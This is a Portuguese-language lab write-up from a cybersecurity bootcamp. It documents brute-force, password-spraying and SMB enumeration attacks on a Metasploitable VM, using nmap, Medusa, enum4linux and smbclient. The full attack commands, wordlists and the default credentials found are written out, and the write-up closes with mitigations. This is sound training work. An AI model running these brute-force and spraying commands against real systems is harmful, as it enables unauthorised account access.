# Simulação de Ataques de Força Bruta e Enumeração com Kali Linux e Medusa

## Visão Geral
Projeto prático educacional desenvolvido no bootcamp de cibersegurança (Santander / DIO) para simular cenários de autenticação fraca, força bruta, *password spraying* e enumeração em ambiente controlado e isolado no VirtualBox, documentando comandos, validações e medidas de mitigação.

> **Aviso:** Todos os testes foram executados exclusivamente em laboratório virtualizado local para fins educacionais.

## Ambiente e Topologia
- **Máquina de ataque:** Kali Linux (VirtualBox)
- **Alvo:** Máquina virtual `192.168.56.101` (`METASPLOITABLE` / `Samba 3.0.20-Debian` / `Damn Vulnerable Web Application v1.0.7`)
- **Ferramentas utilizadas:** `ping`, `nmap`, `medusa` (`v2.3`), `ftp`, navegador com DevTools, `enum4linux` e `smbclient`

## Cenário 1: Força Bruta em FTP
- **Conectividade e varredura:** Teste `ping` com 4 pacotes e `0%` de perda (`rtt avg = 0.475 ms`), seguido de varredura de portas e versões:
  ```bash
  nmap -sV -p 21,22,23,80,443,445,139 192.168.56.101
Foi identificada a porta 21/tcp aberta com vsftpd 2.3.4.
Wordlists criadas:
users1.txt: user, msfadmin, admin, root
pass1.txt: 123456, password, qwerty, msfadmin
echo -e "user\nmsfadmin\nadmin\nroot" > users1.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass1.txt
Ataque com Medusa e validação: Após falha em tentativa manual com admin (530 Login incorrect.), o comando:
medusa -h 192.168.56.101 -U users1.txt -P pass1.txt -M ftp -t 6
encontrou a credencial msfadmin / msfadmin ([SUCCESS]). A conexão manual via ftp 192.168.56.101 confirmou 230 Login successful. e Remote system type is UNIX..

-----------------------------------

Cenário 2: Simulação HTTP e Validação de Autenticação no DVWA
Wordlists criadas:
users2.txt: user, admin, msfadmin, root
pass2.txt: 123456, password, qwerty, admin123, msfadmin
echo -e "user\nadmin\nmsfadmin\nroot" > users2.txt
echo -e "123456\npassword\nqwerty\nadmin123\nmsfadmin" > pass2.txt
Simulação com Medusa (-M http):
medusa -h 192.168.56.101 -U users2.txt -P pass2.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed.' -t 6
O terminal exibiu WARNING: Invalid method para PAGE., FORM. e FAIL=Login failed. e registrou múltiplos [SUCCESS], reforçando a necessidade de validar manualmente as respostas HTTP para evitar falsos positivos.
Validação no navegador e DevTools: O envio de username: user e password: admin@123 em http://192.168.56.101/dvwa//login.php retornou Login failed. Já a autenticação com admin / password abriu a sessão autenticada em http://192.168.56.101/dvwa//index.php (DVWA v1.0.7, Username: admin, Security Level: high, PHPIDS: disabled).

-----------------------------------

Cenário 3: Enumeração SMB, Password Spraying e smbclient
Enumeração com enum4linux:
enum4linux -a 192.168.56.101 | tee enum4_output.txt
Identificou WORKGROUP (Samba 3.0.20-Debian), sessões nulas (username '', password '', NULL share), usuários locais, RID cycling (500-550, 1000-1050) com o SID S-1-5-21-1042354039-2475377354-766472396 e compartilhamentos iniciais (print$, tmp, opt, IPC$, ADMIN$, com acesso observado em //192.168.56.101/tmp).
Password spraying com Medusa (-M smbnt):
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
Encontrou a credencial válida msfadmin / msfadmin ([SUCCESS (ADMIN$ - Access Allowed)]).
Listagem com smbclient:
smbclient -L //192.168.56.101 -U msfadmin
Exibiu os compartilhamentos do WORKGROUP, incluindo msfadmin (Home Directories).

-----------------------------------

Medidas de Mitigação
Substituir senhas padrão/fracas por senhas fortes e únicas, além de adotar MFA quando aplicável.
Desativar sessões nulas, serviços legados ou inseguros e restringir portas expostas (21, 139, 445) via firewall ou segmentação de rede.
Aplicar rate limiting / bloqueio contra tentativas repetidas de login e monitorar logs de autenticação.